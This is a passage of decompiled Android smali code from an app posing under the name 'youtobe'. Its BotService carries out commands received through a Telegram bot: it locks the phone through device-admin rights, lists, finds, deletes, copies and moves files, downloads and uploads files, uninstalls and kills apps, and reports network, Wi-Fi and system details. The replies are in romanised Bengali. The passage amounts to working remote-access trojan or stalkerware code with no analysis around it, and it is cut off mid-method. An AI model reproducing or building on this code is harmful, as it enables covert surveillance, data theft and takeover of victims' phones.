    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1897
    :cond_ae4
    const-string v2, "/lock"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_b25

    .line 1898
    invoke-static {v1}, Lcom/youtobe/app/GuardianAdminReceiver;->isAdminActive(Landroid/content/Context;)Z

    move-result v0
    :try_end_af0
    .catch Ljava/lang/Exception; {:try_start_5a2 .. :try_end_af0} :catch_17cb

    if-eqz v0, :cond_b1d

    .line 1900
    :try_start_af2
    const-string v0, "device_policy"

    .line 1901
    invoke-virtual {v1, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/admin/DevicePolicyManager;

    invoke-virtual {v0}, Landroid/app/admin/DevicePolicyManager;->lockNow()V

    .line 1902
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udd12 Phone lock kore dilam \u2705 (PIN diye khulba)"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_b04
    .catch Ljava/lang/Exception; {:try_start_af2 .. :try_end_b04} :catch_b05

    return-void

    :catch_b05
    move-exception v0

    .line 1904
    :try_start_b06
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v14}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_15d1

    .line 1907
    :cond_b1d
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u274c Remote lock er jonno aage phone e\n\'Uninstall Lock ON\' (device admin) activate korte hobe"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1913
    :cond_b25
    const-string v2, "/dashboard"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_1004

    const-string v2, "/system"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_b37

    goto/16 :goto_1004

    .line 1917
    :cond_b37
    const-string v2, "/uptime"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_b60

    .line 1918
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v2

    .line 1919
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v4, Ljava/lang/StringBuilder;

    move-object/from16 v5, v47

    invoke-direct {v4, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-direct {v1, v2, v3}, Lcom/youtobe/app/BotService;->fmtUptime(J)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n\ud83d\udd0b Deep sleep chara chalu ache"

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1923
    :cond_b60
    const-string v2, "/process"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_ffa

    const-string v2, "/processes"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_b72

    goto/16 :goto_ffa

    .line 1927
    :cond_b72
    const-string v2, "/storage"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_b84

    .line 1928
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->storageInfo()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1931
    :cond_b84
    const-string v2, "/ram"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_b96

    .line 1932
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->ramInfo()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1935
    :cond_b96
    const-string v2, "/cpu"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_ba8

    .line 1936
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->cpuInfo()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1940
    :cond_ba8
    const-string v2, "/ls"

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_bc9

    .line 1941
    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v2

    const/4 v3, 0x4

    if-le v2, v3, :cond_bbf

    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v8

    .line 1942
    :cond_bbf
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1, v8}, Lcom/youtobe/app/BotService;->listFiles(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1945
    :cond_bc9
    const-string v2, "/cd "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-nez v2, :cond_fe1

    const-string v2, "/cd"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_fe1

    const-string v2, "/pwd"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_be3

    goto/16 :goto_fe1

    .line 1950
    :cond_be3
    const-string v2, "/find "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    const/4 v3, 0x6

    if-eqz v2, :cond_bfe

    .line 1951
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->findFiles(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1954
    :cond_bfe
    const-string v2, "/mkdir "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_c19

    .line 1955
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const/4 v3, 0x7

    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->makeDir(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1958
    :cond_c19
    const-string v2, "/delete "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_c35

    .line 1959
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const/16 v3, 0x8

    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->deletePath(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1962
    :cond_c35
    const-string v2, "/rename "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_c65

    const/16 v2, 0x8

    .line 1963
    invoke-virtual {v0, v2}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    const/4 v4, 0x2

    invoke-virtual {v0, v11, v4}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object v0

    .line 1964
    array-length v2, v0
    :try_end_c4d
    .catch Ljava/lang/Exception; {:try_start_b06 .. :try_end_c4d} :catch_17cb

    .line 1965
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-ne v2, v4, :cond_c5f

    const/16 v49, 0x0

    .line 1964
    :try_start_c53
    aget-object v2, v0, v49

    aget-object v0, v0, v44

    invoke-direct {v1, v2, v0}, Lcom/youtobe/app/BotService;->renameFile(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1965
    :cond_c5f
    const-string v0, "\u274c Format: /rename <old> <new>"

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1968
    :cond_c65
    const-string v2, "/copy "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_c92

    .line 1969
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    const/4 v4, 0x2

    invoke-virtual {v0, v11, v4}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object v0

    .line 1970
    array-length v2, v0
    :try_end_c7b
    .catch Ljava/lang/Exception; {:try_start_c53 .. :try_end_c7b} :catch_17cb

    .line 1971
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-ne v2, v4, :cond_c8c

    const/4 v2, 0x0

    .line 1970
    :try_start_c80
    aget-object v4, v0, v2

    aget-object v0, v0, v44

    invoke-direct {v1, v4, v0, v2}, Lcom/youtobe/app/BotService;->copyMove(Ljava/lang/String;Ljava/lang/String;Z)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1971
    :cond_c8c
    const-string v0, "\u274c Format: /copy <src> <dst>"

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1974
    :cond_c92
    const-string v2, "/move "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_cc2

    .line 1975
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    const/4 v4, 0x2

    invoke-virtual {v0, v11, v4}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object v0

    .line 1976
    array-length v2, v0
    :try_end_ca8
    .catch Ljava/lang/Exception; {:try_start_c80 .. :try_end_ca8} :catch_17cb

    .line 1977
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-ne v2, v4, :cond_cbc

    const/16 v49, 0x0

    .line 1976
    :try_start_cae
    aget-object v2, v0, v49

    aget-object v0, v0, v44

    move/from16 v4, v44

    invoke-direct {v1, v2, v0, v4}, Lcom/youtobe/app/BotService;->copyMove(Ljava/lang/String;Ljava/lang/String;Z)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1977
    :cond_cbc
    const-string v0, "\u274c Format: /move <src> <dst>"

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1980
    :cond_cc2
    const-string v2, "/zip "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_cdd

    .line 1981
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const/4 v12, 0x5

    invoke-virtual {v0, v12}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->zipFile(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1984
    :cond_cdd
    const-string v2, "/unzip "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_cf8

    .line 1985
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const/4 v3, 0x7

    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->unzipFile(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1988
    :cond_cf8
    const-string v2, "/download "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_d0b

    .line 1989
    sget-object v2, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v3, Lcom/youtobe/app/BotService$21;

    invoke-direct {v3, v1, v0}, Lcom/youtobe/app/BotService$21;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    invoke-interface {v2, v3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 1992
    :cond_d0b
    const-string v2, "/upload"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_d1b

    .line 1993
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udce4 File upload: ei chat e NOTUN MESSAGE hishebe file attach kore pathiye din \u2014 amon jai sei file save hobe (Document hishebe pathan)"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1998
    :cond_d1b
    const-string v2, "/appinfo "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_d35

    .line 1999
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0, v6}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->appInfoDetailed(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2002
    :cond_d35
    const-string v2, "/permissions "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_d51

    .line 2003
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const/16 v3, 0xd

    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->appPermissions(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2006
    :cond_d51
    const-string v2, "/uninstall "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_d67

    const/16 v2, 0xb

    .line 2007
    invoke-virtual {v0, v2}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->askUninstall(Ljava/lang/String;)V

    return-void

    .line 2010
    :cond_d67
    const-string v2, "/kill "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_d81

    .line 2011
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->killApp(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2015
    :cond_d81
    const-string v2, "/network"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_da9

    .line 2016
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->internetInfo()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->localIpInfo()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2019
    :cond_da9
    const-string v2, "/wifi"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_fd6

    const-string v2, "/scanwifi"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_fd6

    const-string v2, "/wifiinfo"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_dc3

    goto/16 :goto_fd6

    .line 2035
    :cond_dc3
    const-string v2, "/bluetooth"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_dcf

    .line 2036
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->bluetoothCmd()V

    return-void

    .line 2039
    :cond_dcf
    const-string v2, "/hotspot"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2
    :try_end_dd5
    .catch Ljava/lang/Exception; {:try_start_cae .. :try_end_dd5} :catch_17cb

    if-eqz v2, :cond_dfd

    .line 2041
    :try_start_dd7
    new-instance v0, Landroid/content/Intent;

    const-string v2, "android.settings.TETHER_SETTINGS"

    invoke-direct {v0, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2042
    invoke-virtual {v0, v12}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object v0

    .line 2041
    invoke-virtual {v1, v0}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_de5
    .catch Ljava/lang/Exception; {:try_start_dd7 .. :try_end_de5} :catch_de6

    goto :goto_df4

    .line 2044
    :catch_de6
    :try_start_de6
    new-instance v0, Landroid/content/Intent;

    const-string v2, "android.settings.WIRELESS_SETTINGS"

    invoke-direct {v0, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2045
    invoke-virtual {v0, v12}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object v0

    .line 2044
    invoke-virtual {v1, v0}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V

    .line 2047
    :goto_df4
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udcf6 Hotspot settings khola holo (Android hotspot toggle programmatically block kora)"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_15d1

    .line 2051
    :cond_dfd
    const-string v2, "/mobiledata"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2
    :try_end_e03
    .catch Ljava/lang/Exception; {:try_start_de6 .. :try_end_e03} :catch_17cb

    if-eqz v2, :cond_e2b

    .line 2053
    :try_start_e05
    new-instance v0, Landroid/content/Intent;

    const-string v2, "android.settings.panel.action.INTERNET_CONNECTIVITY"

    invoke-direct {v0, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2054
    invoke-virtual {v0, v12}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object v0

    .line 2053
    invoke-virtual {v1, v0}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_e13
    .catch Ljava/lang/Exception; {:try_start_e05 .. :try_end_e13} :catch_e14

    goto :goto_e22

    .line 2056
    :catch_e14
    :try_start_e14
    new-instance v0, Landroid/content/Intent;

    const-string v2, "android.settings.DATA_ROAMING_SETTINGS"

    invoke-direct {v0, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2057
    invoke-virtual {v0, v12}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object v0

    .line 2056
    invoke-virtual {v1, v0}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V

    .line 2059
    :goto_e22
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udcf6 Mobile data settings panel khola holo (API 29+ theke data toggle programmatically block kora)"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_15d1

    .line 2063
    :cond_e2b
    const-string v2, "/airplane"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2
    :try_end_e31
    .catch Ljava/lang/Exception; {:try_start_e14 .. :try_end_e31} :catch_17cb

    if-eqz v2, :cond_e6f

    .line 2066
    :try_start_e33
    invoke-virtual {v1}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v2, "airplane_mode_on"

    invoke-static {v0, v2}, Landroid/provider/Settings$Global;->getInt(Landroid/content/ContentResolver;Ljava/lang/String;)I

    move-result v0
    :try_end_e3d
    .catch Ljava/lang/Exception; {:try_start_e33 .. :try_end_e3d} :catch_e3e

    goto :goto_e3f

    :catch_e3e
    const/4 v0, 0x0

    .line 2070
    :goto_e3f
    :try_start_e3f
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v4, v46

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const/4 v4, 0x1

    if-ne v0, v4, :cond_e4e

    const-string v0, "\u2705 ON"

    goto :goto_e50

    :cond_e4e
    const-string v0, "\u274c OFF"

    :goto_e50
    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n(Android toggle lock kora \u2014 settings khule hat e off/on korte hobe)"

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_e5f
    .catch Ljava/lang/Exception; {:try_start_e3f .. :try_end_e5f} :catch_17cb

    .line 2073
    :try_start_e5f
    new-instance v0, Landroid/content/Intent;

    const-string v2, "android.settings.AIRPLANE_MODE_SETTINGS"

    invoke-direct {v0, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2074
    invoke-virtual {v0, v12}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object v0

    .line 2073
    invoke-virtual {v1, v0}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_e6d
    .catch Ljava/lang/Exception; {:try_start_e5f .. :try_end_e6d} :catch_15d1

    goto/16 :goto_15d1

    .line 2079
    :cond_e6f
    :try_start_e6f
    const-string v2, "/ping "

    invoke-virtual {v10, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_eb5

    .line 2080
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    const-string v2, "[^a-zA-Z0-9.\\-]"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceAll(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    .line 2081
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v4, v43

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, "..."

